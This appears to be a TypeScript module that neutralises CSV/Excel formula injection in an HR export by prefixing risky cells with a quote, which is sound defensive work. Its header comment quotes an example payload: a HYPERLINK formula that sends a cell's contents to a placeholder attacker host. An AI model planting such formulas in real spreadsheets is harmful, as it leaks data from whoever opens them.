/**
 * CSV / Excel formula injection guard (security audit 2026-11-07, L4).
 *
 * A text cell beginning with = + - @ (or a tab / carriage return) is run as a
 * formula when HR opens the export in Excel — e.g. an employee who sets their
 * name to `=HYPERLINK("http://evil/?"&A1,"click")`. Prefixing a single quote
 * makes Excel show it as plain text. Real numbers (including negative ones)
 * are left alone.
 */
const PLAIN_NUMBER = /^[-+]?\d+(?:[.,]\d+)*(?:[eE][-+]?\d+)?$/;

export function neutralizeFormula<T>(value: T): T | string {
  if (typeof value !== 'string' || value.length === 0) return value;
  const first = value[0]!;
  if (first !== '=' && first !== '+' && first !== '-' && first !== '@' && first !== '\t' && first !== '\r') return value;
  if (PLAIN_NUMBER.test(value)) return value;
  return `'${value}`;
}

/** Same guard over every value of every row (for sheet builders). */
export function neutralizeRows<R extends Record<string, unknown>>(rows: R[]): R[] {
  return rows.map((r) => {
    const out: Record<string, unknown> = {};
    for (const [k, v] of Object.entries(r)) out[k] = neutralizeFormula(v);
    return out as R;
  });
}
